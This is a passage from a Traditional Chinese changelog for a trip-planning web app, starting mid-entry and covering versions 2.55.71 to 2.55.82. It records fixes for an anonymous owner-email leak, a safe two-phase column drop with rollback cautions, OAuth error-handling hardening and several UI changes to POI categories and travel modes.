- **`GET /api/health` 的 JSDoc 宣稱回傳 `version: VITE_BUILD_VERSION`** — 該識別字全 repo 只存在於那行註解本身，從未實作，也沒有任何供應來源（vite.config.ts 無 `define:`）。刪除該行；新增 `tests/api/health-endpoint-shape.integration.test.ts` 真的執行 handler 並鎖住回應 key 集合與三條狀態分支（此前唯一「蓋到」503 的是一條比對原始碼字面的 regex）。

### Changed
- `check-migration-safety.sh` 新增 `--pending=<file>`（CI 用，D1 權威）與 exit 2（gate 本身跑不起來 ≠ 安全）；`deploy.yml` 移除 `fetch-depth` 與 `workflow_dispatch` 的 since input（gate 已不看 git）。script header 補上誠實聲明：這是 grep 不是 SQL parser，PASS 只代表這幾條 grep 沒抓到，`DELETE FROM <parent>` 一樣會 CASCADE 砍光而 gate 看都不看。
## [2.55.82] - 2026-07-16

### Security
- **`GET /api/trips` 對匿名訪客洩漏擁有者個資** — 這支無 auth 時走 `WHERE t.published = 1`（公開行程本來就該看得到），但 `baseCols` 無條件 `SELECT u.email AS owner, u.display_name AS owner_display_name`，把擁有者 email **與顯示真名**一起送出。實測 prod：`curl https://trip-planner-dby.pages.dev/api/trips` 零認證回傳 6 個行程，每個都帶真實 email，其中一個是第三方的。`display_name` 同樣是個資（登入時預設帶 Google 真名），對齊專案既有 bar（`_share.ts:154` 匿名分享連結「never expose the owner's name」）。改為 `const includeOwnerPii = !!auth && auth.restrictTrip === undefined`，只有這條為真才 SELECT 這兩欄。匿名仍拿得到 `owner_user_id`（random UUID、非 email、已驗證無反查 oracle）。
- **同一 gate 連帶擋掉 `restrict_trip` 降權 token 撈全站 owner email** — `restrict_trip` token（`isServiceToken=false`、`userId` 有值、綁死單一 trip）原本也過 `auth` 真值判斷，能 `GET /api/trips` 撈出所有 published owner 的 email，繞過自己的 scope。`auth.restrictTrip === undefined` 一併擋掉；ops service token（`restrictTrip` undefined）維持原樣，且目前無 reader 用 owner。
- **連帶修 `owner` 變 optional 後的兩個 client 假設** — `TripPage.tsx` 的 `isTripListItem` type guard 要求 `typeof item.owner === 'string'`，匿名時會把每個 trip 都 filter 掉 → 公開行程頁全空；`TripsListPage.tsx` 四處以 `(t.owner ?? '').toLowerCase() === userEmail` 判斷「我的行程」，未登入時 `'' === ''` 會讓每個行程都判成自己的。前者移除 `owner` 必要性（真正需要的是 tripId/name/published），後者抽出 `isOwnedByUser()` 並加上 `!!userEmail` guard。

## [2.55.80] - 2026-07-16

### Fixed
- **`daily-check.js` 查詢失敗不再靜默回落成假綠燈** — `val()` fallback 在 Promise 被 reject 時原本直接回傳寫死的健康預設值（`status: 'ok'`），今天實測 `.env.local` 缺 `CLOUDFLARE_API_TOKEN` 時，`apiErrors`（D1 4xx/5xx 查詢）、`requestErrors`（未完成請求）、`auditAnomaly`（異常刪除偵測）三個檢查全部因認證失敗而完全沒執行，卻回報「0 issues」——只有 `dataHygiene` 因為自己包了 try/catch 才正確顯示 warning。改為：查詢失敗時附上真實錯誤訊息、把 `status` 降級為 `warning`，並同步在 `build-daily-check-msg.js` 補上 `apiErrors`/`sentry`/`requestErrors` 的 `.error` 顯示分支（比照既有 `dataHygiene` 模式）。根因（本機 `.env.local` 需要重新填入 rotate 後的 `CLOUDFLARE_API_TOKEN` 值）需要人工提供憑證，非 code 可修復範圍。

## [2.55.79] - 2026-07-16

### Removed
- **`pois.photos` DROP COLUMN（Phase 2/2 —— 純 migration，零 runtime code）** — 承 v2.55.78：欄位由 migration 0038 (v2.12 Wave 3) 加入，計畫由「`scripts/populate-poi-photos.js` 從 Wikimedia Commons 抓填」餵資料，但**該 script 從未存在**（`git log --all --diff-filter=A` 掃全歷史無此檔），且**結構上從無寫入路徑**（`pois/[id].ts` 的 `ALLOWED_FIELDS`、`_poi.ts` 的 INSERT 欄位表與 `COALESCE_FIELDS`、`enrich.ts` 的 UPDATE 全不含 photos）→ **與 row 數無關、恆為 NULL**（活 prod 抽驗非 NULL 0 筆）。`sqlite_master` 只有 `pois` 表本身引用該欄（無 index / trigger / view / CHECK）→ 純結構移除，零資料損失。Rollback 見 `migrations/rollback/0086_pois_drop_photos_rollback.sql`（與 0038 原定義逐字相同）。

### Changed
- **API contract：三個端點的回應少掉 `photos` key（已知、零讀者）** — v2.55.78 部署驗證時發現取 POI 的路徑分兩種，DROP 的影響完全不同。**具名** SELECT（`SELECT ... p.photos ...`）DROP 後會 `no such column` 500 —— 只有 `_merge.ts` 的 `fetchEntryPoisByEntries` 屬此，v2.55.78 已移除，**這才是拆兩個 PR 的原因**。**星號** SELECT（`SELECT *` / `RETURNING *`）不具名引用欄位，DROP 後只少回一欄、不報錯，但 key 會靜默消失 —— 今天仍帶 photos 的有 `hotel.photos` 與 `hotel.parking[].photos`（`_merge.ts:82` 與 `:101` 兩條 `SELECT * FROM pois`，都經 `:251` 的 `{ ...hotelPoi, parking: [...] }` 原樣攤進 `days?all=1`）、`PATCH /api/pois/:id` 的回應（`:52` `RETURNING *` → `:66` `json(newRow)`），以及 audit snapshot（`:42`/`:82`）。值恆為 null 且零可執行讀者，故無害。**教訓**：查「還有誰讀這欄」時 grep 欄位名對星號 SELECT **無效**，要另外 grep `SELECT *` / `RETURNING *`。本次初稿正是靠 grep 只抓到 `hotel.photos`、漏掉同一函式 19 行後的 parking 那條 —— 由 `/review` 的 data-migration 與 maintainability specialist 各自獨立抓出。

### 測試
- **新增 PRAGMA schema 鎖**（`tests/unit/migration-0086-drop-pois-photos.test.ts`）：`PRAGMA table_info('pois')` 驗 `photos` 已消失，並以「相鄰欄（price / rating / place_id / category / type）仍存在」作正面對照 —— 沒有這個對照，「查不到 photos」也可能只是 PRAGMA 壞了。補齊 v2.55.78 那個 whitelist 測試**刻意不驗**的那一半（該測試 schema-independent，鎖的是「photos 不在 whitelist」）。

### ⚠️ 回滾地板（本次新增的運維約束）
- **v2.55.79 套用後，CF Pages 不能再一鍵回滾到 v2.55.78 以前的部署。** v2.55.77 的 `_merge.ts:149` 仍是具名的 `p.photos`，對已 DROP 的 schema 會 `no such column` → `/api/trips/:id/days` 與 `/entries/:eid` 全 500。而儀表板的「Rollback to this deployment」正是出事時的直覺反射，那一鍵會把局部故障放大成全站 500。**要回滾到 v2.55.78 以前：先 apply `migrations/rollback/0086_pois_drop_photos_rollback.sql`，再回滾部署。** 同理，pre-0086 的 D1 dump 做**表級/部分** restore 需先套 rollback（整庫 from-scratch restore 自帶 CREATE TABLE，不受影響）—— 注意 `scripts/backup-prod-d1.sh` 自稱「migration apply 前的安全網」並印出 restore 指令，但它產出的 artifact 正好被本 migration 破壞。已寫入 migration 與 rollback 兩個檔。由 `/review` 的 adversarial pass 抓出：原本 40 行只論證了正向競態，完全沒寫鏡像的反向情境。

### 部署順序（load-bearing）
- **本 PR 含 `migrations/**`（PR A 刻意不含）。** merge 後 `.github/workflows/deploy.yml` 會命中 `paths:['migrations/**']` 自動 apply —— 這正是本 PR 要的：此時線上 code（v2.55.78，已於 2026-07-16 部署驗證）早已不引用 photos，DROP 對流量是 no-op。承重的是「PR A 不含、PR B 含」這個對比，不是完整檔案清單。
- **Phase 1 部署驗證實測結果**（v2.55.78 / merge commit `efa11c81`）：master CI success、Lighthouse CI success；`/api/health`、`/api/trips/:id/days`、`?all=1`、`/entries/:eid`、SPA root 全 200；`timeline[].master` 的 photos key **已消失**（證明新 code 真的在服務，而非「沒爆炸」的弱訊號）；prod bundle grep `timeline-rail-lightbox-open` / `stop-lightbox` / `tp-lightbox` / `放大檢視` **全 0 命中**，而同一批 chunk 的 `timeline-rail-row` / `-edit` / `-delete` / `-detail` 全部命中（正面對照，證明 grep 有效且抓對 chunk）。**且 `deploy.yml` 全程未觸發**（最後一次執行是 2026-07-13 的 `deed14dd`）—— 拆分策略如設計運作，DROP 時機由本 PR 掌握。
- 先例 0085（`trip_days DROP COLUMN title`）：Phase 1 = #1016 (v2.55.49)、Phase 2 = #1017 (v2.55.50)。

## [2.55.78] - 2026-07-16

### Removed
- **POI 照片功能 + `<StopLightbox>` 整個移除（Phase 1/2 —— 純 code，DROP COLUMN 走 v2.55.79）** — migration 0038 (v2.12 Wave 3) 加了 `pois.photos` JSON 欄位，計畫由「`scripts/populate-poi-photos.js` 從 Wikimedia Commons 抓填」餵 StopLightbox 的 photo carousel。實測：**那個 script 從未存在**，且結構上從來沒有任何寫入路徑（`functions/api/pois/[id].ts` 的 `ALLOWED_FIELDS` 不含 photos）—— 這欄與 POI 筆數無關、恆為 NULL。所以 prod 上那個面板永遠只渲染「📷 照片功能即將推出」，一個從未兌現的承諾。owner 裁示清除。**連 component 一起刪，不只拆照片面板**：`/review` 的 design specialist 抓到、實測確認——StopLightbox 唯一入口是 `TimelineRail` 的 ⛶ 鈕，而該鈕在 `{expanded && ...}` 包住的 `.tp-rail-detail` 裡（必須先展開那一列才點得到）；`.tp-rail-detail-desc` **無 line-clamp**（說明/備註本來就全文顯示），所以 component 檔頭宣稱的「expanded reading surface beyond the inline accordion」是假的；展開列還多給細類 label、星等/價位/營業時間、備選景點與編輯 affordance。**它彈出的 modal 是背後那一列的真子集**，照片是它唯一獨有的內容 —— 照片沒了，存在理由也沒了。它也不屬 DESIGN.md 「Modal 限定情境」四款（Confirm/Input/Popover/Critical-attention）任何一款，當初站得住腳正是因為「圖片燈箱」是 modal 的慣例情境。**選擇刪 component 對齊 SoT，而非放寬 SoT 遷就 code。** 連帶清除：`PoiPhoto` 型別、`TimelineEntryData.photos`、`mapDay.ts` 的 `parsePhotos`/`isSafePhotoUrl`、`days/_merge.ts` SELECT 的 `p.photos`、audit rollback 的 `TABLE_COLUMNS.pois` whitelist、⛶ 鈕與其 testid。

### Changed
- **SoT 三方同步（code + DESIGN.md + mockup，同 PR 前進）** — `terracotta-preview-v2.html`（CLAUDE.md:42 明定與 DESIGN.md **同為** UI/UX truth）移除 action card「放大檢視 / open StopLightbox」+ 4 顆 ⛶ 鈕 + 更正 TripHealthBanner 規格裡指向已刪 component 的敘述；漏改它會讓 SoT 說按鈕存在、code 說不存在，依專案規則「Code mismatch = bug」反而是 code 被判定為缺陷。DESIGN.md：移除 Allowed Modal Components 的 `<StopLightbox>` 列並記錄移除理由、`:153` tone 套用範圍移除 `.tp-lightbox`、Material & Effects 新增 **Photos 條文**（全站不做 POI 照片/artwork/縮圖；陳述「從未有過任何資料」的不變量而非會過期的筆數快照；重開照片的付費前提）。
- **修正三處長期存在的假敘述** — (1) DESIGN.md:276 例外條款寫「**POI photo** 上的浮動按鈕」是誤稱：全站 POI 卡零 `<img>`，`.explore-poi-cover` 是 `<div aria-hidden>` + `linear-gradient`（code 自己的註解就寫「cover placeholder — 16:9 漸層」），SoT mockup 的 `.tp-add-poi-photo` 同樣是漸層 + pin icon；改為「POI 卡 cover 漸層上的」。**同行的 `blur(14px)` 宣稱是真的**（13 處走 `var(--blur-glass)` 命中），不動。(2) `main.tsx` 註解宣稱 `?focus=:eid` 會「開 StopLightbox」—— codebase 從來沒有 `focus → setLightboxOpen` 的路徑（`?focus` 只展開 inline），那句一直是假的。(3) DESIGN.md:659 把 `<StopLightbox>` 定義為「圖片燈箱」，被本 PR 直接證偽。

### 測試
- **新增 rollback whitelist 鎖**（`tests/api/rollback.integration.test.ts`）：0062/0078 的慣例**包含測試鎖**，原本只抄了 handler 註解沒抄鎖。**突變驗證**——把 `'photos'` 加回 `TABLE_COLUMNS.pois`（正是這個慣例要防的錯）→ 新測試 2 failed，而在此之前**全套 3728 tests 無一會紅**。也是本檔第一個覆蓋 snapshot 分支（`invalidSnapshotCols`）的測試（既有 0078 測試走 diff/update 分支）。刻意 schema-independent（whitelist 在 SQL 前短路），測試名已誠實反映它鎖的是「photos 不在 whitelist」而非「欄位已消失」——後者由 v2.55.79 的 PRAGMA 測試驗。
- `timeline-rail-toolbar-pencil`：原本 `getByTestId` 鎖住 ⛶ 存在，改為 `queryByTestId(...).toBeNull()` 反向鎖住移除。
- **驗證在真實 Phase 1 狀態下跑**（0086 移出 `migrations/`）—— `tests/api/setup.ts` 用 `fs.readdirSync` 從**磁碟**建測試 D1，untracked 的 migration 會被偷偷套用、驗到錯誤的 schema 狀態。`tsc --noEmit` src/functions 皆真 exit 0、`npm run lint` exit 0、`npm test` 425 檔/3720 全綠、`npm run test:api` 93 檔/1084 全綠。`/review` 7 specialist + red-team 共 14 findings（13 fixed / 1 記錄不修）、`/cso --diff` 0 findings（淨移除攻擊面：1 個不可信 JSON parser + 3 個 DB 來源 URL 輸出點）。

### 部署順序（load-bearing）
- **本 PR 刻意不含任何 `migrations/**` 檔。** `.github/workflows/deploy.yml` 命中 `paths:['migrations/**']` 就**自動**跑 `wrangler d1 migrations apply --remote`，且與 CF Pages build **平行**、通常搶先（workflow 自己的註解 :12-17 寫明）。那是為 additive migration 設計的，對 DROP COLUMN 正好相反 —— 欄位先消失、舊 code 還在服務 30-90s，`SELECT ... p.photos` 會讓 `/api/trips/:id/days` 與 `/entries/:eid` 直接 500（每次開行程頁都打的端點）。拆兩 PR 反向利用同一個 path filter 來強制順序：本 PR 不觸發 workflow、只部署 photos-free 的 code；v2.55.79 只含 migration 0086，等本 PR 部署驗證通過才 merge。
- **完全照抄 0085 先例**（`trip_days DROP COLUMN title`）：Phase 1 = PR #1016 (v2.55.49, code)、Phase 2 = PR #1017 (v2.55.50, DROP)，兩個 PR 相隔 12 分鐘、皆 PATCH。0085 的註解一字不差地寫著同一個理由。反例不要學：0062/0068/0078 的註解都寫「單一 PR」，但 deploy.yml 建於 2026-04-13 早於三者 —— 它們是「前人也曝險過」的紀錄，不是安全背書。

## [2.55.77] - 2026-07-15

### Fixed
- **未授權 owner 的聊天請求會永久卡死 tp-request 佇列（prod 事故根治）＋ 補上 owner 自助授權入口** — penyin（某行程 owner）在聊天室送出 AI 排程訊息，但他從未授權 AI，`peekPendingRequest` 每輪 `sort=asc` 撈最舊 open 請求 → 反覆撞同一筆 `mint-restricted` 的 `no_consent`（MINT_FAILED）→ api-server fail-closed 不 spawn → **這一筆之後所有人的請求全被餓死**。而 penyin 在「帳號 → 已連結應用」只找得到撤銷、**沒有任何授權入口**（新授權卡只在 NewTripPage），無從自救。三段修復：**(A) ChatPage 授權 gate**——送出時 `GET /api/account/ai-authorization`，未授權（含 GET 讀取失敗 fail-closed）→ 攔下、不建死請求、跳底部 `AiConsentSheet`（sign-off variant B），點「授權並送出」→ `POST` 建 Consent → 續送；「取消」→ 保留輸入不建請求。**(B) mint-restricted queue-jam park**——遇 `no_consent` 在丟 `PERM_DENIED` 前把該 request park 成 `failed` + 寫授權指引 reply（peek 只撈 open/processing → 跳過解隊列），並連動把 linked `trip_health_reports`／`trip_note_ai_jobs` 的 pending row 也標 failed（否則永遠 pending）；沿用既有 `failed` status（0049 CHECK 值域）免 migration，刻意非 `db.batch` 原子化（park 優先、隊列先解）。**(C) ConnectedAppsPage 授權入口卡**——penyin 直覺找的那頁補上 `AiAuthorizeCard`。
- **adversarial review 連帶修 3 處**：**(F1，critical)** `POST /api/requests` 的 30 秒去重原本無 status 濾網 —— owner 授權後重送同一訊息會在 30 秒內 dedupe 撞回剛 park 的 `failed` 請求（HTTP 200）、`inflightId` 綁到死 id、SSE 立刻回 failed，**授權成功但下一次重送看似又失敗**，破壞此修復自己的 happy path；加 `AND status IN ('open','processing')`，終結狀態不得遮蔽合法重送（仍擋 open 請求的雙擊）。**(F2)** ChatPage 授權狀態 GET 失敗原本維持 `null`（不攔）→ 未授權 owner 陷入「送出→後端 park→提示重送並在跳窗授權，但 sheet 只在 `false` 才開、`null` 永不轉 `false`→跳窗永不出現」死循環；改 fail-closed 成 `false`（與 AiAuthorizeCard 同端點同行為一致、可從 sheet 授權復原）。**(F3/F4/F7 記錄為 accepted-risk／follow-up**：park 在授權「拒絕」路徑寫入是刻意設計且限縮在必失敗的請求；非 no_consent 的確定性 mint 失敗（如 owner 查無）仍可能卡 peek head，屬 trip 刪除已 cascade 的低機率路徑，留待通用 attempts→park follow-up；F1 修好後 F7 的重送死結已解）。**(F5)** 修正 park 註解誤稱 linked row 皆可 UPSERT 自癒——`trip_health_reports`（PK=trip_id）下次健檢覆寫復原，但 `trip_note_ai_jobs`（UNIQUE request_id）不會，卡住的 pending row 會殘留（無害、僅虛增計數，容忍）。

### 測試
- `requests.integration.test.ts` 補 2 案（真 D1）：park 成 failed 的請求不遮蔽合法重送→建新 open 請求（F1 回歸）／open 請求雙擊仍 dedupe 回同一筆。`chat-page-consent-gate.test.tsx` 補 4 案：GET fail-closed 跳 sheet／授權 POST 失敗顯錯不關 sheet／SSE failed 撈 reply 顯示後端 park 指引（incident 核心）／撈 reply 失敗落通用訊息。`ai-consent-sheet.test.tsx` 補 Escape-while-busy 抑制。`oauth-mint-restricted-endpoint.test.ts` 既有 park SQL-shape + 連動 cascade + park 失敗仍 PERM_DENIED。`tsc --noEmit` 綠、`npm test` 全綠、`test:api` 全綠。Claude adversarial subagent ＋先前 `/cso`＋`/review` 三次獨立審查。

## [2.55.76] - 2026-07-15

### Fixed
- **Sentry noise filter 補第三個 SW-register 訊息變體「Rejected」（daily-check 抓到 issue 7525493273）** — vite-plugin-pwa 自動注入的 `registerSW.js` 呼叫 `navigator.serviceWorker.register()` 沒有 `.catch()`，慢速裝置上 reject 會冒泡成 unhandled rejection 進 Sentry。既有 `SW_REGISTER_NOISE_RE` 靠訊息文字比對已擋掉兩個變體（「Timed out...」「Operation has been aborted」），但這次 Sentry 回報的 value 就只是通用的「Rejected」，訊息文字比對抓不到，改認 stack frame（`filename=/registerSW.js`，透過 Sentry API 拉原始 event 驗證過確實存在此 frame）。**codex adversarial review 抓到第一版過寬**：只認 frame、不管 value，會連同一呼叫點上真正有意義的錯誤（CSP 擋、precache 壞掉等）一起靜默吞掉；收斂成「`value` 恰為 `"Rejected"` 且 frame 命中才 drop」，並加 `exceptionValues.length === 1` 守衛避免誤殺 `Error.cause`／`AggregateError` 多值 event 裡的 sibling 有效訊息。

### 測試
- `sentry-noise-filter.test.ts` 補 5 案例：drop 目標變體／保留無 frame 的通用「Rejected」／保留多值 chain 裡夾帶該 noise 的 event／near-miss 字串（大小寫、空白、包裝文字）不誤殺／保留同呼叫點但有意義訊息的真實錯誤（CSP block）。`tsc --noEmit` 綠、`npm test` 全綠（425 檔／3728）。純 client-side telemetry filter，`/cso --diff` 掃描 0 findings（無 SQL／auth／CI/CD／secrets 攻擊面）。

## [2.55.75] - 2026-07-14

### Fixed
- **每日行程頁正選 POI 顯示 Google 細類 label（拉麵／神社／百貨）— 補回 v2.30.14 弄丟的細類** — 使用者回報「POI 分類完成但每日行程頁沒顯示新分類」。v2.55.73 的細分類（`poiCategoryLabel(category)` → 拉麵／神社／百貨）在探索頁與展開後的**備選** POI 卡都有，但**正選（master, `sortOrder=1`）POI 沒有**：TimelineRail 主卡的類型 badge 走 `deriveTypeMeta` 只產 8 大粗類（景點／用餐…，刻意如此、驅動三色 tone），而 v2.30.14 把 master 從獨立「正選卡」升格併進「景點說明」section 時，只搬了 rating／price／hours、**漏掉細類 label**。資料本就即時 JOIN（`_merge.ts` 帶 `p.category`），純顯示層缺口。修法：TimelineRail「景點說明」加一個 `.tp-rail-poi-type` 細類 span＝`poiCategoryLabel(master.category)`。**只取細類、不 fallback 粗類 `poi.type`**（與備選卡不同）——正選已有相鄰的 collapsed row 粗類 badge，若 fallback 會冒出跟 badge 重複的粗類回聲（adversarial review 抓到、已修）；無 Google `primaryType` 時正選 pill 不顯示。collapsed row 粗類 badge 與三色 tone 不變。DESIGN.md 同步「正選細類 label」規則。

### 測試
- TDD 紅→綠（`timeline-rail-restaurants`）：master `category=ramen_restaurant` → 景點說明顯示「拉麵」細類 pill（非粗類「用餐」）；master 只有粗類 `type=shopping`、無 category → 景點說明**不冒**細類 pill（＝ adversarial「粗類回聲」finding 的回歸鎖）。`tsc --noEmit` 綠、`npm test` 全綠（425 檔／3723）。純前端顯示層，3 行 RailRow，無 schema／API 變更。

## [2.55.74] - 2026-07-13

### Fixed
- **OAuth token／request 端點錯誤處理 null-safe 硬化（2026-07-12 prod 事故根治）＋ adversarial 連帶修 2 處** — 2026-07-12 18:10–23:50 UTC prod `/api/oauth/token` 短暫回「非-2xx ＋ 字面 `null` JSON body」，舊 `const json = await res.json()`（`json=null`）在錯誤處理的 `json.error` 上爆 `null is not an object (evaluating 'json.error')`，把真正的 HTTP 狀態碼整個蓋掉 → api-server 的 `tokenHelper.getToken()` 失敗、**daily-check ＋ tp-request 一起停 spawn**，且錯誤訊息完全誤導排查（報告檔名用台灣日期、cron log 時戳為 UTC）。修法：三處 token mint（`get-tripline-token.js` fetchFresh／`cron-shared.ts` mintToken／`tripline-api-server.ts` mintRestricted）一律 `(await res.json().catch(() => null)) ?? {}`（同時擋「非-JSON body」與「字面 null body」兩種）＋ `typeof json.access_token !== 'string'` 守衛（防 `{}` 之類非字串 token 送成 `Bearer [object Object]`），錯誤訊息保留 HTTP status 可診斷。`cron-shared.ts` makeApiClient 對「200 但 body 空／非-JSON（例：CF 200-HTML edge block）」改 fail-loud（舊裸 `res.json()` 對空 body 一樣 throw SyntaxError，這裡只是收斂成講清楚 body 問題的訊息；已驗所有 caller 端點目前都回 JSON body）。**adversarial（Claude subagent）連帶抓到並修**：(1) `tripline-api-server.ts` 另兩處未硬化的裸 `res.json()`——`peekPendingRequest`（null body→`data.items` 爆）與 `tripHasPending` reaper——各依 caller 契約收斂**不同**的 null-body 安全預設（peek→不 spawn／mint→throw／reaper→**err toward keep-alive、`return true` 保活著的 session 不被誤 reap**，非盲套 `?? {}` 否則會從 throw→catch→true 變成 return false 誤 reap）；(2) `google-poi-refresh-30d.ts` first-batch 的 `/401|Unauthorized/` 偵測吃 path 內「401」子字串——makeApiClient fail-loud 訊息含 path 後，POI id 含 401（如 1401）遇空-body 200 會誤判成「API key rejected」exit，改精準比對 status-position `/(?:→ |\()401\b/`（連帶修既有 non-ok 訊息同款 substring 脆弱性）。

### 測試
- 行為測試（`get-tripline-token-null-safe.test.ts`，補強 source-grep）：mock fetch 跑 503+null／502+null（斷言訊息不含「is not an object」＝舊 bug 證據）／非-JSON body／**非-2xx＋有 error body（驗診斷訊息保留 status＋OAuth error＝修復核心價值）**／`{access_token:{}}` 拒發／合法 token 正常回傳。`round8a-scripts-security.test.ts`：鎖三處完整 null-safe idiom（含 `?? {}`）＋ typeof-string 守衛＋makeApiClient fail-loud＋`peekPendingRequest`／reaper 不再用裸 `const data = (await res.json()) as`。refresh-30d 401 regex 以 node 驗 6 情境（真 401 endpoint／mint／Unauthorized 命中；path 含 401 的空-200／500 不誤判）。`npm test` 全綠（425 檔／3719）。純後端 infra 腳本錯誤處理，無 UI／無 schema 變更。

## [2.55.73] - 2026-07-13

### Added
- **POI 分類細化：Explore 篩選改「動態細類 chip」＋ 全站顯示 Google 原始細分類** — 使用者回報 POI 分類太粗（只有 8 大類，大量細分被壓成「景點」），要求「直接用 Google 原始分類分出更細的項目」。`pois.category` 早已存 Google Places `primaryType` 原始值 → 純顯示／篩選層改動，無 schema 變更。**(1) 細類對照表**：`poiCategory.ts` 新增 `GOOGLE_PRIMARY_TYPE_LABELS`（~120 條常見旅遊 primaryType → 中文細類，如 `ramen_restaurant`→拉麵、`sushi_restaurant`→壽司、`cafe`→咖啡廳、`shinto_shrine`→神社、`buddhist_temple`→寺廟、`aquarium`→水族館、`art_gallery`→美術館、`department_store`→百貨公司、`shopping_mall`→購物中心、`subway_station`→地鐵站、`guest_house`→民宿），並含 generic 值（`tourist_attraction`→景點、`lodging`→飯店、`store`→商店）防英文外漏。**(2) `poiCategoryLabel` 5 路分流**：純 CJK curated（拉麵／浮潛）原樣回傳 → 細類表命中回中文細類 → 8 大類 whitelist 值回對應 label → **未收錄的純 snake_case 英文 primaryType 直接顯示英文（Title Case，依使用者「沒對應到中文的就顯示英文、事後補救」讓缺漏 mapping 可見）** → 純雜訊（數字／emoji／全形）回乾淨粗類（不噴垃圾）。全站經 `poiCategoryLabel`／`poiMeta` 的顯示（TimelineRail／收藏／POI 卡片）自動細化。**(3) ExplorePage 動態 chip（Variant C）**：5 固定 subtab（為你推薦／景點／美食／住宿／購物）改為「為你推薦」＋ 由當前搜尋結果的 distinct 細類動態生成 chip（帶父類三色 tone、數量 badge、依數量排序），前 4 個 inline、其餘收進原生 `<details>`「更多」選單；chip 生成與 filter 共用同一 `poiCategoryLabel(...) ?? '其他'` 運算式 → 保證一致，卡片 `poi-category` 改顯細類 label。chip 由「當前結果」推導（單次搜尋通常 5-15 種）→ 天然避開 100+ 全集爆炸。

### Fixed
- **新搜尋重置細類 filter（防 stale label 靜默隱藏結果）** — 選了某細類後做新搜尋，若該細類在新結果消失、再於後續搜尋出現，殘留的 `category` 會靜默 snap 回並隱藏其他結果。改為勝出的搜尋提交結果時一併 `setCategory('all')`（在 handler 重置而非 effect，符合 RBP-23）。
- **`bed_and_breakfast` 粗類映射修正** — 原被 `mapGooglePrimaryTypeToPoiType` 誤歸 attraction，改歸 hotel（b&b 本就是 lodging），連帶讓「民宿」細類 chip 的 tone 確定為 sage、不再隨結果順序閃動。

### 測試
- TDD 紅→綠。`poi-category`：generic／8 粗類值 → 中文、有辨識度 primaryType → 細類 label、未收錄英文 → Title Case 英文（事後補救）、`bed_and_breakfast`→hotel；`poi-search-helpers`：`poiMeta` 未收錄英文顯英文。`explore-page`：動態細類 chip 生成＋數量＋排序、無結果、>4 「更多」overflow 選單點選過濾、卡片顯細類 label、點 chip 過濾＋is-active／aria-selected、新搜尋重置 filter 回歸（3 段搜尋隱藏結果 gate）；`explore-page-category-label`／`explore-filter-empty-state` source-grep 斷言更新為新 pattern。`tsc --noEmit` 綠、本 diff 相關測試檔全綠。2 原始碼（`poiCategory.ts`／`ExplorePage.tsx`）＋ 5 test。

## [2.55.72] - 2026-07-13

### Changed
- **交通方式：地鐵／火車／高鐵改為「選了即存、預設用駕車估車程距離」（修復「設定成火車按關閉沒作用」）** — 使用者回報在 TravelPill 對話框選「火車」後按「關閉」沒作用。根因：`train`／`metro`／`hsr` 過去是「純手填」方式（`TRAVEL_METHODS.auto=false`）——選了不會立即送出，要在「需要多少分鐘？」欄位填數字並 blur（`commitManual`，`!minValid` 直接早退）才寫入；若沒填分鐘就按「關閉」，`handleSelectMethod` 未 `patch`、`handleClose` 的 `flush` 是 no-op → 選擇無聲丟失。依使用者要求，非單軌的大眾運輸一律改為「預設用駕車 Google DRIVE 估車程與距離、選了即存」（單軌保留沖繩 Yui 特殊處理），手填分鐘變成選填覆寫。三處對齊：**(1)** `travelMode.ts` 的 `metro`／`train`／`hsr` `auto` 改 `true`（picker 選了即 `submit`，同駕車／步行／單軌／公車）；**(2)** 後端 `segments/_shared.ts resolveSegmentTravel` 把「非單軌 transit 缺 min → throw 400」改為「非單軌 transit → `computeGoogle` DRIVE 估」（`submode` 原樣保留），POST/PATCH `/segments` 不再對 `train`／`metro`／`hsr`／bare transit 強制 min；**(3)** `recompute-travel.ts` 的 batch dispatch 把「bus-only DRIVE、其餘假設 manual 而跳過」泛化為「非單軌 transit 一律 DRIVE 重算、保留 `submode`」，使 `source='google'` 的 train 段搬動後也會被重估而非留 stale。手填分鐘（`source='manual'`）仍一律鎖定跳過，覆寫語意不變。
- **EditEntryPage 3-mode 編輯器「大眾運輸」分鐘同步改選填** — 對齊上述原則：`validation` 不再對 transit 強制 `1–1440`（留空放行、有填才驗範圍），save body 僅在有填分鐘時帶 `min`（留空＝後端 DRIVE 估），UI label 改「分鐘（選填）」、提示改「留空＝用駕車估車程，填了則鎖定手動值」（原「Japan Google Routes 沒 transit 資料，請手動填」已過時）。

### 測試
- TDD 紅→綠。後端：`segments-post` 新增 `metro`／`train`／`hsr` 不帶 min → 201 + `source=google` 參數化測試、bare transit 無 min → DRIVE（有座標）／stale（缺座標）；`segments-patch` 將「transit 無 min → 400」改為「200 + 軟失敗 stale」；`recompute` 新增「`source=google` 的 train 段 → DRIVE 重算、`submode=train` 保留、不跳過」。前端：`travel-mode` auto 集合斷言更新為含 `metro`／`train`／`hsr`；`travel-pill-tap-switch` 將地鐵手填測試改為 `metro`／`train`／`hsr` chip 點擊即 PATCH（不帶 min）＋「火車選了按關閉仍存」回歸＋火車手填覆寫；`edit-entry-page` 新增「選大眾運輸不填分鐘 → POST 不帶 min」。`tsc --noEmit`（src＋functions）綠、觸及測試檔隔離重跑綠。4 原始碼（`travelMode.ts`／`segments/_shared.ts`／`recompute-travel.ts`／`EditEntryPage.tsx`；`TravelPillDialog` 邏輯經 `auto` flag 自動涵蓋、未改）＋ 6 test。

## [2.55.71] - 2026-07-13

### Fixed
- **交通段「同一地點」→「不需計算路程」正名 ＋ 放開卡在「車程計算中」無法改交通方式** — 兩個 TravelPill 相關 UX 修正。**(1) 正名**：`trip_segments.no_travel` 段舊字「同一地點」對「有移動但算不出路程」的段語意不符（如 Day1 桃園國際機場→成田國際機場，跨國航班 Google Routes 算不出開車路線 → 後端 recompute 走 catch 不寫 row），一律改為中性「不需計算路程」，涵蓋 timeline pill（`TravelPill`）、列印／分享面（`tripPrintData`），以及設定它的控制項（`TravelPillDialog` 選項列、`EditEntryPage` 免交通 toggle 與說明文案）。後端 `no_travel` flag、健檢 prompt、segments API 全部不動。**(2) 放開 missing 段編輯**：pair 完全沒有 `trip_segments` row（missing，如上述算不出的航班段、刪除／搬日後的新相鄰對）時，timeline pill 過去 `isInteractive = !!segment && !!tripId` → 無 segment 即渲染成不可點 `<div>`、卡在「車程重新計算中」status chip 無從修改。放開：`TravelPill` 新增 `fromEntryId`/`toEntryId` prop，missing 但兩端 entry id ＋ tripId 齊時 `canCreate=true` → pill 變可點 `<button>`；`TravelPillDialog` 的 `segmentId` 改選填，無 `segmentId` 時 `save`/`onStale` 走既有 `POST 